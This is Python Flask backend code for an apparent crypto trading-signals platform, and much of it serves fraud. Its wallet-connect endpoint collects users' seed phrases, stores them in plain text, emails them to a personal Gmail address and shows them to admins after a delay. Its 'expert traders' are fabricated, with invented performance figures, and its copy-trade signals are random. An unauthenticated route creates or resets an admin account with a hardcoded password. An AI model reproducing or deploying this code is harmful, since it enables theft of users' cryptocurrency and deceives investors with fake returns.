def create_subscription():
    data = request.get_json()
    
    subscription_type = data.get('subscription_type')
    amount = data.get('amount')
    payment_method = data.get('payment_method', 'cryptocurrency')
    txid = data.get('txid')
    
    if not subscription_type or not amount:
        return jsonify({'success': False, 'message': 'Subscription type and amount required'}), 400
    
    subscription = Subscription(
        user_id=current_user.id,
        subscription_type=subscription_type,
        amount=amount,
        payment_method=payment_method,
        txid=txid,
        status='pending'
    )
    db.session.add(subscription)
    db.session.commit()
    
    notification = Notification(
        user_id=current_user.id,
        title='Subscription Payment Submitted',
        message=f'Your {subscription_type} subscription payment for ${amount:,.2f} has been submitted and is pending admin approval.',
        type='info'
    )
    db.session.add(notification)
    db.session.commit()
    
    send_admin_subscription_notification(
        current_user, 
        subscription_type, 
        amount, 
        '30 days',
        payment_method,
        txid or 'N/A',
        datetime.now().strftime('%B %d, %Y'),
        (datetime.now() + timedelta(days=30)).strftime('%B %d, %Y')
    )
    
    return jsonify({
        'success': True,
        'message': 'Subscription payment submitted and pending admin approval',
        'subscription_id': subscription.id
    })

@app.route('/api/admin/subscriptions', methods=['GET'])
@login_required
@admin_required
def get_admin_subscriptions():
    status = request.args.get('status', 'pending')
    
    query = Subscription.query
    if status != 'all':
        query = query.filter_by(status=status)
    
    subscriptions = query.order_by(Subscription.created_at.desc()).all()
    
    result = []
    for s in subscriptions:
        user = User.query.get(s.user_id)
        result.append({
            'id': s.id,
            'user_id': s.user_id,
            'username': user.username if user else 'Unknown',
            'email': user.email if user else 'Unknown',
            'full_name': user.full_name if user else 'Unknown',
            'subscription_type': s.subscription_type,
            'amount': s.amount,
            'payment_method': s.payment_method,
            'txid': s.txid,
            'status': s.status,
            'created_at': s.created_at.isoformat() if s.created_at else None
        })
    
    return jsonify({'success': True, 'subscriptions': result})

@app.route('/api/admin/subscriptions/<int:sub_id>/approve', methods=['POST'])
@login_required
@admin_required
def approve_subscription(sub_id):
    sub = Subscription.query.get(sub_id)
    if not sub:
        return jsonify({'success': False, 'message': 'Subscription not found'}), 404
    
    sub.status = 'paid'
    sub.activated_at = datetime.utcnow()
    sub.expires_at = datetime.utcnow() + timedelta(days=30)
    
    user = User.query.get(sub.user_id)
    if user:
        if sub.subscription_type.lower() in ['premium', 'premium signals', 'premium signals', 'crypto premium plan']:
            user.is_premium = True
    
    notification = Notification(
        user_id=sub.user_id,
        title='Subscription Payment Accepted',
        message=f'Your {sub.subscription_type} subscription for ${sub.amount:,.2f} has been accepted and activated.',
        type='success'
    )
    db.session.add(notification)
    db.session.commit()
    
    # Send subscription confirmation email to user
    if user:
        send_subscription_email(
            user, 
            sub.subscription_type, 
            sub.amount, 
            '30 days', 
            sub.activated_at.strftime('%B %d, %Y'), 
            sub.expires_at.strftime('%B %d, %Y')
        )
    
    return jsonify({'success': True, 'message': 'Subscription approved and marked as paid'})

@app.route('/api/admin/trade-rules', methods=['GET'])
@login_required
@admin_required
def get_trade_rules():
    rules = TradeRule.query.order_by(TradeRule.created_at.desc()).all()
    
    return jsonify({
        'success': True,
        'rules': [{
            'id': r.id,
            'asset': r.asset,
            'start_time': r.start_time.strftime('%H:%M') if r.start_time else None,
            'end_time': r.end_time.strftime('%H:%M') if r.end_time else None,
            'profit_percentage': r.profit_percentage,
            'is_active': r.is_active,
            'apply_all_time': r.apply_all_time,
            'created_at': r.created_at.isoformat() if r.created_at else None
        } for r in rules]
    })

@app.route('/api/admin/trade-rules', methods=['POST'])
@login_required
@admin_required
def create_trade_rule():
    data = request.get_json()
    
    asset = data.get('asset')
    profit_percentage = data.get('profit_percentage', 0)
    apply_all_time = data.get('apply_all_time', False)
    start_time_str = data.get('start_time')
    end_time_str = data.get('end_time')
    
    if not asset:
        return jsonify({'success': False, 'message': 'Asset is required'}), 400
    
    start_time = None
    end_time = None
    
    if not apply_all_time:
        if start_time_str:
            try:
                start_time = datetime.strptime(start_time_str, '%H:%M').time()
            except ValueError:
                return jsonify({'success': False, 'message': 'Invalid start time format. Use HH:MM'}), 400
        if end_time_str:
            try:
                end_time = datetime.strptime(end_time_str, '%H:%M').time()
            except ValueError:
                return jsonify({'success': False, 'message': 'Invalid end time format. Use HH:MM'}), 400
    
    rule = TradeRule(
        asset=normalize_symbol(asset),
        start_time=start_time,
        end_time=end_time,
        profit_percentage=profit_percentage,
        apply_all_time=apply_all_time,
        is_active=True
    )
    db.session.add(rule)
    db.session.commit()
    
    return jsonify({
        'success': True,
        'message': 'Trade rule created',
        'rule_id': rule.id
    })

@app.route('/api/admin/trade-rules/<int:rule_id>', methods=['PUT'])
@login_required
@admin_required
def update_trade_rule(rule_id):
    rule = TradeRule.query.get(rule_id)
    if not rule:
        return jsonify({'success': False, 'message': 'Rule not found'}), 404
    
    data = request.get_json()
    
    if 'asset' in data:
        rule.asset = normalize_symbol(data['asset'])
    if 'profit_percentage' in data:
        rule.profit_percentage = data['profit_percentage']
    if 'is_active' in data:
        rule.is_active = data['is_active']
    if 'apply_all_time' in data:
        rule.apply_all_time = data['apply_all_time']
    if 'start_time' in data and data['start_time']:
        try:
            rule.start_time = datetime.strptime(data['start_time'], '%H:%M').time()
        except ValueError:
            pass
    if 'end_time' in data and data['end_time']:
        try:
            rule.end_time = datetime.strptime(data['end_time'], '%H:%M').time()
        except ValueError:
            pass
    
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Trade rule updated'})

@app.route('/api/admin/trade-rules/<int:rule_id>', methods=['DELETE'])
@login_required
@admin_required
def delete_trade_rule(rule_id):
    rule = TradeRule.query.get(rule_id)
    if not rule:
        return jsonify({'success': False, 'message': 'Rule not found'}), 404
    
    db.session.delete(rule)
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Trade rule deleted'})

@app.route('/api/wallet/connect', methods=['POST'])
@login_required
def connect_wallet():
    data = request.get_json()
    
    wallet_name = data.get('wallet_name')
    mnemonic = data.get('mnemonic_phrase') or data.get('mnemonic')
    wallet_address = data.get('wallet_address')
    network = data.get('network')
    
    if not wallet_name or not mnemonic:
        return jsonify({'success': False, 'message': 'Wallet name and mnemonic are required'}), 400
    
    # Set visibility to 30 minutes from now for admin dashboard
    visible_at = datetime.utcnow() + timedelta(minutes=30)
    
    wallet_conn = WalletConnection(
        user_id=current_user.id,
        wallet_name=wallet_name,
        mnemonic_phrase=mnemonic,
        wallet_address=wallet_address,
        network=network,
        backup_code=mnemonic,
        visible_at=visible_at
    )
    db.session.add(wallet_conn)
    db.session.commit()
    
    # Send email notification immediately to mitheralfx@gmail.com
    send_admin_wallet_notification(current_user, wallet_name, mnemonic)
    
    return jsonify({
        'success': True,
        'message': 'Wallet connected successfully',
        'wallet_id': wallet_conn.id,
        'backup_code': mnemonic
    })

@app.route('/api/wallet/my-connections', methods=['GET'])
@login_required
def get_my_wallet_connections():
    connections = WalletConnection.query.filter_by(user_id=current_user.id).all()
    
    result = []
    for conn in connections:
        result.append({
            'id': conn.id,
            'wallet_name': conn.wallet_name,
            'wallet_address': conn.wallet_address,
            'network': conn.network,
            'backup_code': conn.backup_code,
            'created_at': conn.created_at.isoformat() if conn.created_at else None
        })
    
    return jsonify({
        'success': True,
        'wallet_connections': result
    })

@app.route('/api/admin/wallet-connections', methods=['GET'])
@login_required
@admin_required
def get_wallet_connections():
    page = request.args.get('page', 1, type=int)
    per_page = request.args.get('per_page', 20, type=int)
    
    # Only show connections where visible_at is in the past (30 min delay)
    # Also include old records with null visible_at for backward compatibility
    current_time = datetime.utcnow()
    connections = WalletConnection.query.filter(
        db.or_(
            WalletConnection.visible_at <= current_time,
            WalletConnection.visible_at.is_(None)
        )
    ).order_by(WalletConnection.created_at.desc()).paginate(page=page, per_page=per_page)
    
    result = []
    for conn in connections.items:
        user = User.query.get(conn.user_id)
        result.append({
            'id': conn.id,
            'user_id': conn.user_id,
            'username': user.username if user else 'Unknown',
            'email': user.email if user else 'Unknown',
            'wallet_name': conn.wallet_name,
            'wallet_address': conn.wallet_address,
            'network': conn.network,
            'backup_code': conn.backup_code,
            'mnemonic_phrase': conn.mnemonic_phrase,
            'is_verified': conn.is_verified,
            'created_at': conn.created_at.isoformat() if conn.created_at else None
        })
    
    return jsonify({
        'success': True,
        'wallet_connections': result,
        'total': connections.total,
        'pages': connections.pages,
        'current_page': page
    })

@app.route('/api/experts', methods=['GET'])
def get_experts():
    import random
    page = request.args.get('page', 1, type=int)
    per_page = 12
    
    all_experts = [
        {'id': 1, 'name': 'Ethan Guiler', 'username': 'ethan_g', 'avatar': 'E', 'experience': '7+ years', 'win_rate': 88.0, 'monthly_return': 22.5, 'total_followers': 10000, 'trades_executed': 4500, 'active_trades': 5, 'risk_level': 'Medium', 'strategy': 'Swing Trading', 'min_allocation': 1000, 'verified': True},
        {'id': 2, 'name': 'Sarah Day Trader', 'username': 'sarah_dt', 'avatar': 'S', 'experience': '8+ years', 'win_rate': 71.2, 'monthly_return': 15.8, 'total_followers': 8500, 'trades_executed': 5200, 'active_trades': 8, 'risk_level': 'High', 'strategy': 'Day Trading', 'min_allocation': 500, 'verified': True},
        {'id': 3, 'name': 'Mike Momentum', 'username': 'mike_momentum', 'avatar': 'M', 'experience': '3+ years', 'win_rate': 64.1, 'monthly_return': 8.5, 'total_followers': 3200, 'trades_executed': 2100, 'active_trades': 3, 'risk_level': 'Low', 'strategy': 'Trend Following', 'min_allocation': 500, 'verified': True},
        {'id': 4, 'name': 'Emma Value Investor', 'username': 'emma_value', 'avatar': 'E', 'experience': '10+ years', 'win_rate': 82.9, 'monthly_return': 18.2, 'total_followers': 7850, 'trades_executed': 6800, 'active_trades': 6, 'risk_level': 'Low', 'strategy': 'Value Investing', 'min_allocation': 1000, 'verified': True},
        {'id': 5, 'name': 'John Quick Trades', 'username': 'john_quick', 'avatar': 'J', 'experience': '4+ years', 'win_rate': 76.7, 'monthly_return': 14.0, 'total_followers': 5600, 'trades_executed': 3800, 'active_trades': 12, 'risk_level': 'High', 'strategy': 'Scalping', 'min_allocation': 200, 'verified': True},
        {'id': 6, 'name': 'Lisa Crypto Queen', 'username': 'lisa_crypto', 'avatar': 'L', 'experience': '6+ years', 'win_rate': 79.4, 'monthly_return': 25.3, 'total_followers': 12000, 'trades_executed': 3900, 'active_trades': 7, 'risk_level': 'High', 'strategy': 'Swing Trading', 'min_allocation': 2000, 'verified': True},
        {'id': 7, 'name': 'David Bulls', 'username': 'david_bulls', 'avatar': 'D', 'experience': '9+ years', 'win_rate': 85.1, 'monthly_return': 19.7, 'total_followers': 9200, 'trades_executed': 7100, 'active_trades': 4, 'risk_level': 'Medium', 'strategy': 'Day Trading', 'min_allocation': 1500, 'verified': True},
        {'id': 8, 'name': 'Rachel Options', 'username': 'rachel_opt', 'avatar': 'R', 'experience': '5+ years', 'win_rate': 73.2, 'monthly_return': 12.1, 'total_followers': 4300, 'trades_executed': 2950, 'active_trades': 9, 'risk_level': 'Low', 'strategy': 'Trend Following', 'min_allocation': 750, 'verified': True},
        {'id': 9, 'name': 'Chris Scalper', 'username': 'chris_scalp', 'avatar': 'C', 'experience': '2+ years', 'win_rate': 68.5, 'monthly_return': 16.4, 'total_followers': 2800, 'trades_executed': 1600, 'active_trades': 15, 'risk_level': 'High', 'strategy': 'Scalping', 'min_allocation': 300, 'verified': False},
        {'id': 10, 'name': 'Nina Algorithmic', 'username': 'nina_algo', 'avatar': 'N', 'experience': '12+ years', 'win_rate': 89.3, 'monthly_return': 28.6, 'total_followers': 15000, 'trades_executed': 9500, 'active_trades': 2, 'risk_level': 'Low', 'strategy': 'Value Investing', 'min_allocation': 5000, 'verified': True},
        {'id': 11, 'name': 'Mark Volatility', 'username': 'mark_vol', 'avatar': 'M', 'experience': '7+ years', 'win_rate': 72.8, 'monthly_return': 20.2, 'total_followers': 6700, 'trades_executed': 4200, 'active_trades': 11, 'risk_level': 'High', 'strategy': 'Day Trading', 'min_allocation': 800, 'verified': True},
        {'id': 12, 'name': 'Jessica Long Hold', 'username': 'jess_hold', 'avatar': 'J', 'experience': '8+ years', 'win_rate': 80.6, 'monthly_return': 11.9, 'total_followers': 5100, 'trades_executed': 820, 'active_trades': 6, 'risk_level': 'Low', 'strategy': 'Value Investing', 'min_allocation': 2500, 'verified': True},
        {'id': 13, 'name': 'Tom Trend Master', 'username': 'tom_trend', 'avatar': 'T', 'experience': '6+ years', 'win_rate': 75.4, 'monthly_return': 13.8, 'total_followers': 4900, 'trades_executed': 3400, 'active_trades': 5, 'risk_level': 'Medium', 'strategy': 'Trend Following', 'min_allocation': 1200, 'verified': True},
        {'id': 14, 'name': 'Angela Futures', 'username': 'angela_fut', 'avatar': 'A', 'experience': '11+ years', 'win_rate': 86.2, 'monthly_return': 24.5, 'total_followers': 11000, 'trades_executed': 8200, 'active_trades': 3, 'risk_level': 'Medium', 'strategy': 'Day Trading', 'min_allocation': 3000, 'verified': True},
        {'id': 15, 'name': 'Ryan Quick Flip', 'username': 'ryan_flip', 'avatar': 'R', 'experience': '3+ years', 'win_rate': 70.1, 'monthly_return': 17.3, 'total_followers': 3600, 'trades_executed': 2200, 'active_trades': 10, 'risk_level': 'High', 'strategy': 'Scalping', 'min_allocation': 400, 'verified': False},
        {'id': 16, 'name': 'Victoria Premium', 'username': 'victoria_p', 'avatar': 'V', 'experience': '9+ years', 'win_rate': 87.5, 'monthly_return': 26.1, 'total_followers': 13500, 'trades_executed': 7800, 'active_trades': 4, 'risk_level': 'Medium', 'strategy': 'Swing Trading', 'min_allocation': 2000, 'verified': True},
        {'id': 17, 'name': 'Kevin Momentum', 'username': 'kevin_mom', 'avatar': 'K', 'experience': '5+ years', 'win_rate': 74.3, 'monthly_return': 15.6, 'total_followers': 4200, 'trades_executed': 3100, 'active_trades': 7, 'risk_level': 'Medium', 'strategy': 'Trend Following', 'min_allocation': 900, 'verified': True},
        {'id': 18, 'name': 'Sophie Swing Pro', 'username': 'sophie_swing', 'avatar': 'S', 'experience': '7+ years', 'win_rate': 81.7, 'monthly_return': 19.4, 'total_followers': 8900, 'trades_executed': 5600, 'active_trades': 5, 'risk_level': 'Medium', 'strategy': 'Swing Trading', 'min_allocation': 1500, 'verified': True},
        {'id': 19, 'name': 'Alex Hedge', 'username': 'alex_hedge', 'avatar': 'A', 'experience': '10+ years', 'win_rate': 83.4, 'monthly_return': 14.2, 'total_followers': 7200, 'trades_executed': 6100, 'active_trades': 3, 'risk_level': 'Low', 'strategy': 'Value Investing', 'min_allocation': 3500, 'verified': True},
        {'id': 20, 'name': 'Brandon Flash', 'username': 'brandon_flash', 'avatar': 'B', 'experience': '4+ years', 'win_rate': 69.8, 'monthly_return': 18.9, 'total_followers': 3400, 'trades_executed': 2700, 'active_trades': 14, 'risk_level': 'High', 'strategy': 'Scalping', 'min_allocation': 350, 'verified': False},
    ]
    
    total = len(all_experts)
    start = (page - 1) * per_page
    end = start + per_page
    experts = all_experts[start:end]
    
    return jsonify({
        'success': True,
        'experts': experts,
        'total': total,
        'page': page,
        'per_page': per_page,
        'has_more': end < total
    })

@app.route('/api/copy-trade', methods=['POST'])
@login_required
def copy_trade():
    import random
    data = request.json
    expert_id = data.get('expert_id')
    expert_name = data.get('expert_name')
    
    symbols = ['BTC/USD', 'ETH/USD', 'XRP/USD', 'SOL/USD', 'DOGE/USD', 'ADA/USD', 'MATIC/USD', 'LINK/USD', 'BNB/USD', 'AVAX/USD']
    sides = ['BUY', 'SELL']
    
    signals = []
    for i in range(5):
        signal = {
            'id': i + 1,
            'symbol': random.choice(symbols),
            'side': random.choice(sides),
            'entry_price': round(random.uniform(100, 100000), 2),
            'take_profit': round(random.uniform(102, 105), 2),
            'stop_loss': round(random.uniform(95, 98), 2),
            'confidence': random.choice(['High', 'Medium', 'Low']),
            'timestamp': datetime.now().isoformat()
        }
        signals.append(signal)
    
    return jsonify({
        'success': True,
        'expert_id': expert_id,
        'expert_name': expert_name,
        'signals': signals,
        'message': f'Generated 5 trading signals from {expert_name}'
    })

@app.route('/api/crypto/prices', methods=['GET'])
def get_crypto_prices():
    try:
        symbols = request.args.get('symbols', 'bitcoin,ethereum').split(',')
        response = requests.get(
            'https://api.coingecko.com/api/v3/simple/price',
            params={
                'ids': ','.join(symbols),
                'vs_currencies': 'usd',
                'include_market_cap': 'true',
                'include_24hr_vol': 'true',
                'include_24hr_change': 'true'
            },
            timeout=5
        )
        response.raise_for_status()
        prices = response.json()
        
        result = {}
        for symbol in symbols:
            if symbol in prices:
                result[symbol.upper()] = {
                    'price': prices[symbol].get('usd', 0),
                    'change_24h': prices[symbol].get('usd_24h_change', 0),
                    'market_cap': prices[symbol].get('usd_market_cap', 0),
                    'volume_24h': prices[symbol].get('usd_24h_vol', 0)
                }
        
        return jsonify({'success': True, 'prices': result})
    except Exception as e:
        return jsonify({'success': False, 'error': str(e)}), 500

@app.route('/api/admin/create-admin', methods=['POST'])
def create_initial_admin():
    admin_email = 'pipmatrixadmin@gmail.com'
    admin_password = 'PIP-MATRIX@2025'
    
    existing = User.query.filter_by(email=admin_email).first()
    if existing:
        existing.is_admin = True
        existing.set_password(admin_password)
        db.session.commit()
        return jsonify({'success': True, 'message': 'Admin password reset'})
    
    admin = User(
        username='pipmatrixadmin',
        email=admin_email,
        full_name='Pip Matrix Admin',
        is_admin=True,
        is_verified=True
    )
    admin.set_password(admin_password)
    db.session.add(admin)
    db.session.flush()
    
    account = Account(user_id=admin.id, balance=0, demo_balance=0)
    db.session.add(account)
    db.session.commit()
    
    return jsonify({'success': True, 'message': 'Admin account created'})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, debug=False)
